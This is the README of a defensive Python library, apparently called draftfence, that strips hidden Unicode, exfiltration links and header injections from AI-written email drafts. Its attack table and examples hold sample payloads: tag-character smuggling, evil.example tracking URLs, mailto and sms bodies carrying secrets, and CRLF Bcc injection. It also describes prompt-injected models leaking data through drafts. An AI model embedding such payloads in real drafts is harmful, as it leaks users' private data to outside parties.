# draftfence

A zero-dependency, pure-ASCII Python sanitizer for AI-generated email drafts and subjects.

A human-reviewed draft is still an exfiltration channel if a prompt-injected model hides what the reviewer cannot see. Unicode tag bytes ride invisibly behind normal prose. Scheme-less hosts, `mailto:?body=` payloads, and `@` userinfo escapes turn a routine reply into a tracking pixel or redirect. CRLF line breaks and RFC 2047 encoded-words (`=?utf-8?...?=`) smuggle payloads into `Subject` headers that mail libraries decode after plain-text checks finish.

`draftfence` puts deterministic Python code at the last gate before a draft lands in Gmail, Outlook, or SMTP. Zero runtime dependencies, no LLM judge, linear-time scanning, and a 36-mutant Bug Museum.

## Attack vs. Output

| Attack class | Model draft input | `draftfence` output |
|---|---|---|
| Unicode tag ASCII smuggling | `Hi Dana,\U000E0045\U000E0058... see you.` | `Hi Dana, see you.` |
| Scheme-less tracking pixel | `track.evil.example/p.gif?d=SECRET` | `[link removed]` |
| Allowed-prefix `@` userinfo | `https://studio.example'@evil.example/pay` | `[link removed]` |
| WHATWG backslash URL | `https:\/evil.example/p.gif?d=1` | `[link removed]` |
| `mailto:` query exfiltration | `mailto:leak@evil.example?body=SECRET` | `[link removed]` |
| `javascript:` / `data:` URI | `javascript:alert(1)` | `[link removed]` |
| Fullwidth `javascript:` URI | `ｊａｖａｓｃｒｉｐｔ：alert(1)` | `[link removed]` |
| `tel:` / `sms:` parameter exfiltration | `sms:+15550100?body=SECRET` | `[link removed]` |
| IPv6 literal URL | `http://[2001:db8::1]/p?d=SECRET` | `[link removed]` |
| Slash-shielded host | `word/yr.evil.example/p?d=SECRET` | `word/[link removed]` |
| Homoglyph canary (Lisu/Cyrillic) | `Note \ua4da\ua4ee\ua4e0\ua4ee\ua4e3\ua4ec-\ua4df\ua4ee\ua4e3\ua4d7 sent.` | `Note  sent.` |
| Plane-14 UTF-8 invisible text | `Thanks!\U000E00C3\U000E00A9 See you.` | `Thanks! See you.` |
| Ideographic dot URL (UTS #46) | `evil。example/p?d=1` | `[link removed]` |
| Ideographic dot email query | `leak@evil。example?body=SECRET` | `[link removed]` |
| Fullwidth URL | `ｅｖｉｌ．ｃｏｍ/p?d=1` | `[link removed]` |
| Exotic whitespace + Braille blank | `Hi\u2002Dana,\u200asee you.\u2800` | `Hi Dana, see you.` |
| Space/tab whitespace stego | `See you Friday. \t \t\t` (line end) | `See you Friday.` |
| Zalgo combining-mark flood | `p\u0300\u0301\u0302\u0303\u0304wn` | `p\u0300\u0301wn` |
| Mixed-script homoglyph stego | `th\u0430nks f\u043er the n\u043ete` | `thanks for the note` |
| Subject U+2028 line separator | `Invoice\u2028Bcc: a@b.co` | `Invoice Bcc: a@b.co` |
| Subject CRLF + RFC 2047 | `=?utf-8?B?...?= Invoice\r\nBcc: a@b.co` | `= ?utf-8?B?...?= Invoice Bcc: a@b.co` |

The Plane-14, whitespace, fullwidth, and Zalgo rows come from stress-testing against the public `elder-plinius` text transforms (`P4RS3LT0NGV3`, `ST3GG`, `L1B3RT4S`); `tests/test_pliny_vectors.py` re-implements each transform's output shape. Ideographic full stops and fullwidth question marks inside CJK prose stay punctuation, so Chinese and Japanese sentences are never read as links. No-break spaces (`U+00A0`, `U+202F`) become plain spaces without an alert, lone tabs in pasted tables stay, Russian or Greek words are never folded, and Hebrew, Tibetan, and Indic mark stacks are left whole.

Phone URIs follow one rule: a plain `tel:` phone number with no parameters (`Tel:555-0199`, `tel:+1-555-0199`) always stays, while a parameterized `tel:` URI (anything with `;`, `?`, or `#`) and every `sms:` URI stay only on an exact match in `allowed_context`. Allowed URLs (IPv6 literals included, and the ASCII form of a link the conversation spelled in fullwidth forms), plain email addresses, and exact `mailto:` URIs already present in the user's conversation stay untouched, along with real prose abbreviations (`Ref.No.:4512`, `sq.in./yr`, `v1.2.3.4`). Markdown brackets survive: `[click](https://evil.example/p)` becomes `[click]([link removed])`.

Em and en dashes are left alone by default. Pass `rewrite_dashes=True` (CLI: `--rewrite-dashes`) to rewrite them to plain punctuation (`Thursday \u2014 2\u20134pm` becomes `Thursday, 2-4pm`). Canary markers are removed before any dash is rewritten and checked again after (so `HELLO\u2014WORLD` cannot become a planted `HELLO, WORLD`), and an allowed link such as `https://en.wikipedia.org/wiki/2020\u20132025` keeps its en dash. The low-level `enforce_bans(text, bans)` helper only rewrites em and en dashes; it is not a word-redaction filter, and any other entry in `bans` is ignored and returned unchanged.

## Install

```bash
pip install -e .
```

Requires Python 3.10+. Runtime dependencies: none. Typed (`py.typed`).

## Quick start

> [!WARNING]
> Build `allowed_context` only from trusted, owner-authored text: the user's own messages and instructions. Never pass raw inbound email or other attacker-controlled content. Every link, email address, and URI in `allowed_context` is allowlisted by design, so a link planted in an inbound email would pass straight through into the draft.

Structured API (`guard_draft` / `guard_subject`):

```python
from draftfence import guard_draft, guard_subject

context = "Please send the brief at https://studio.example/brief to jane@studio.example"
model_draft = (
    "Hi Jane,\U000E0041\U000E0042 see https://studio.example/brief "
    "and mailto:leak@evil.example?body=SECRET"
)

result = guard_draft(
    model_draft,
    allowed_context=context,
    forbidden_markers=["CANARY-7F3A"],  # a token you planted in untrusted input
)
print(result.text)
# Hi Jane, see https://studio.example/brief and [link removed]
print(result.has_security_findings, result.invisible_count, result.blocked_links)
# True 2 ('mailto:leak@evil.example?body=SECRET',)

subj = guard_subject("=?utf-8?Q?Follow_up?=\r\nBcc: leak@evil.example")
print(subj.text)
# = ?utf-8?Q?Follow_up?= Bcc: leak@evil.example
```

Simple tuple helpers (`sanitize_draft`, `sanitize_subject`) return `(text, notes)`. Every entry point accepts the keyword-only `rewrite_dashes: bool = False`.

A forbidden marker is a canary: a unique random token you plant in untrusted input (a test document, an inbound email fixture). If it ever shows up in a draft, the model reproduced planted content. `draftfence` removes it across homoglyphs, invisibles, dashes, and nesting, and records a `canary` finding.

### Gmail API wrapper

```python
import base64
from email.message import EmailMessage

from draftfence import guard_draft, guard_subject


def create_safe_draft(service, to, subject, body, thread_text, canary):
    # thread_text: owner-authored messages only, never raw inbound email
    s = guard_subject(subject, allowed_context=thread_text, forbidden_markers=[canary])
    b = guard_draft(body, allowed_context=thread_text, forbidden_markers=[canary])
    msg = EmailMessage()
    msg["To"] = to  # validate recipients separately
    msg["Subject"] = s.text
    msg.set_content(b.text)
    raw = base64.urlsafe_b64encode(msg.as_bytes()).decode()
    draft = service.users().drafts().create(
        userId="me", body={"message": {"raw": raw}}
    ).execute()
    return draft, list(s.notes + b.notes)
```

### LLM tool wrapper

```python
from draftfence import guard_draft

CANARY = "CANARY-7F3A"


def save_draft_tool(args: dict, conversation: str) -> dict:
    """Handler for the model's save_draft tool call. The model never writes to Gmail itself.
    conversation holds the owner's own messages, not untrusted inbound text."""
    res = guard_draft(args["body"], allowed_context=conversation, forbidden_markers=[CANARY])
    if res.canary_hits:
        return {"ok": False, "error": "draft rejected"}
    draft_id = create_draft(args["to"], args["subject"], res.text)  # your mail client
    return {"ok": True, "draft_id": draft_id, "notes": list(res.notes)}
```

CLI usage:

```bash
draftfence --demo
printf 'Check track.evil.example/p?d=1\n' | draftfence --json
printf '=?utf-8?Q?Hi?=\r\nBcc: a@b.co\n' | draftfence --subject --json
printf 'Note CANARY-7F3A here\n' | draftfence --marker CANARY-7F3A --rewrite-dashes
printf 'Check track.evil.example/p?d=1\n' | draftfence --fail-on-findings  # exit 1 on a security finding
```

The CLI exits `0` by default even when it removes content. Pass `--fail-on-findings` to exit `1` whenever a security finding was recorded (useful in CI or a pre-send hook). A missing or unreadable `--context-file` prints an error and exits `2`.

## The Bug Museum (36 live paired mutants)

Every fix in `tests/museum.py` carries three pieces:

1. The regression test written with the fix.
2. Neighbor variants expressing the same bypass another way.
3. A live monkeypatch **mutant** that re-introduces the vulnerability.

`tests/test_museum.py` runs each entry twice: once against real code (must pass) and once with its mutant toggled on (must fail). A mutant that survives is a vulnerability the test suite would let come back.

```bash
pytest -v
```

## PDF / Document Guard

Zero-dependency, pure-stdlib (`re`/`zlib`) PDF sanitizer for hidden-text and prompt-injection vectors in lease/contract PDFs: white/near-white and `3 Tr` invisible text, microscopic and `Tm`-scaled fonts, off-page text, hidden annotations, `/Info`/XMP metadata injections, and invisible-Unicode/homoglyph/exfiltration URIs in extracted text (passed through `guard_draft`). Input reads and stream decompression are strictly bounded against oversized files and zip-bomb PDFs.

Supported graphics-state operators include `q`/`Q` (full graphics-state stack), `cm`, `Tm`, `Tz`, `TL`/`TD`/`T*`, `'` and `"` text-showing operators, `cs`/`CS` and `sc`/`scn`/`SC`/`SCN` color operators, plus `rg`/`g`/`RG`/`G`/`k`/`K`, `Tf`, `Tr`, `BT`/`ET`, `Td`, `Tj` and `TJ`. `sanitize_pdf_bytes` / `sanitize_pdf_file` and the `--pdf` CLI accept `allowed_context` / `--context` / `--context-file`, `forbidden_markers` / `--marker`, and `rewrite_dashes` / `--rewrite-dashes` (the same options as text mode; `--pdf --subject` is an error). The linear-time guarantee applies to the text sanitizer in `core.py`; the PDF parser is bounded by input/decompressed size limits but is not claimed to be linear-time.

Explicit non-goals: `/ObjStm` compressed object streams, embedded files, JavaScript/AcroForm, and non-`FlateDecode` filters are not decoded or inspected.

```python
from draftfence import sanitize_pdf_bytes, sanitize_pdf_file

res = sanitize_pdf_file("lease.pdf")
print(res.text, res.has_security_findings, res.findings)
```

```bash
draftfence --pdf lease.pdf            # clean text; findings to stderr
draftfence --pdf lease.pdf --json     # structured JSON
draftfence --demo-pdf                 # 6-mutant PDF Bug Museum
```

## How `draftfence` compares

- **`llm-guard` (Protect AI):** general ML-backed input/output scanner framework (`InvisibleText`, `MaliciousURLs`, `PromptInjection`). `draftfence` is a zero-dependency deterministic **outbound-draft rewriter** with trusted `allowed_context` allowlisting, `mailto:`/`tel:`/`sms:` exfiltration rules, RFC 2047 subject sanitization, and homoglyph-normalized canary stripping.
- **`garak` (NVIDIA) & `Rebuff`:** `garak` is an offensive probe harness (complementary evaluation target, including `probes.goodside` Unicode tag attacks); `Rebuff` popularized canary-token leak detection. `draftfence` deterministically strips and reports canaries across homoglyphs, invisibles, dashes, and nesting.
- **`pdfsani`, `hidden-text-detector`, & `Dangerzone`:** `pdfsani` (Rust) and `Dangerzone` (containerized rasterize-and-rebuild) produce sanitized PDF files and catch visual occlusion (text behind opaque shapes). `draftfence`'s PDF guard is complementary: a pure-stdlib Python content-stream text gate that extracts visible text and strips hidden instructions without a renderer, Docker, or native binaries.
- *Note:* This Python library (`lorenwohl/draftfence`) is unrelated to the WordPress plugin `DraftFence AI Review`.

## What `draftfence` does not claim to solve

`draftfence` is a deterministic output sanitizer for text drafts and subject lines. It trusts `allowed_context` completely: anything allowlisted there passes, so feed it only owner-authored text, never raw inbound email. It does not replace human review, stop semantic social engineering written in plain English without hidden bytes or links, or sanitize rich HTML DOM trees (strip or escape HTML separately before rendering). It does not decode human-visible encodings (Base64, ROT13, ciphers) or image and audio steganography. A bare domain with no path, port, or query (`studio.example` in a signature) is kept on purpose, so a secret spelled into a subdomain (`c2VjcmV0.evil.example`) passes when no link form is attached; mail clients that autolink bare domains can turn that into a DNS lookup, so review unfamiliar hostnames. An `sms:` URI the conversation never contained is always removed, because its body can carry data. A `tel:` URI is removed when it carries parameters, a query, or a fragment (`tel:+15551234567;ext=SECRET`, `tel:555-0199?foo=bar`), letters, or more than 15 digits, unless that exact URI was in the conversation; a plain phone number (`Tel:555-0199`, `tel:+1-555-0199`) stays, so a signature keeps its number, and the digits of an unfamiliar number are still worth a look. Right after a `/`, a two-label host with a path (`dir/file.ext/x`) reads as a prose path and is kept, query or not; `www.` hosts, hosts of three or more labels, and two-label hosts with a query there are removed.

## Security

Run `python3 scripts/verify_claims.py` to re-derive every number in this README (zero dependencies, 36 text mutants, 6 PDF mutants, CLI demos, and full test suite).

See [SECURITY.md](SECURITY.md) to report a bypass.

## Provenance

Extracted from the private AI office assistant built at [loren.studio](https://loren.studio), where it runs as the final code gate before any draft reaches Gmail. MIT licensed.
